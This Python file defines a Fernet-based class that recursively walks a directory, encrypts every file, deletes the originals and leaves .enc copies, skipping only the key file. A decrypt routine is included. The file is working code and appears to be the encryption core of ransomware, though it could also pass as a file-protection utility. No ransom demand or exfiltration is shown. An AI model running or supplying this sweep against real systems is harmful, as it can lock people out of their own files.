from cryptography.fernet import Fernet
from pathlib import Path
import os


IGNORED_EXTENSIONS = {".enc"}
IGNORED_FILES = {"secret.key"}


class Encrypt:
    def __init__(self, key: bytes):
        self.f = Fernet(key)

    def encrypt_file(self, filepath: Path) -> Path:
        data = filepath.read_bytes()
        token = self.f.encrypt(data)
        out_path = (
            filepath.with_suffix(filepath.suffix + ".enc")
            if filepath.suffix
            else Path(str(filepath) + ".enc")
        )
        out_path.write_bytes(token)

        try:
            filepath.unlink()
            print(f"[+] Encrypted and deleted: {filepath}")
        except Exception as e:
            print(f"[!] Could not delete {filepath}: {e}")

        return out_path

    def decrypt_file(self, enc_path: Path) -> Path:
        data = enc_path.read_bytes()
        plain = self.f.decrypt(data)
        if enc_path.name.endswith(".enc"):
            orig_name = enc_path.name[:-4]
            out_path = enc_path.with_name(orig_name)
        else:
            out_path = enc_path.with_suffix("")
        out_path.write_bytes(plain)
        return out_path

    def process_directory(self, directory: Path, mode: str = "encrypt") -> None:
        for root, dirs, files in os.walk(directory):
            for fname in files:
                if fname in IGNORED_FILES:
                    continue
                full = Path(root) / fname
                if mode == "encrypt":
                    if full.suffix in IGNORED_EXTENSIONS:
                        continue
                    self.encrypt_file(full)
                else:  # decrypt
                    if not full.name.endswith(".enc"):
                        continue
                    self.decrypt_file(full)
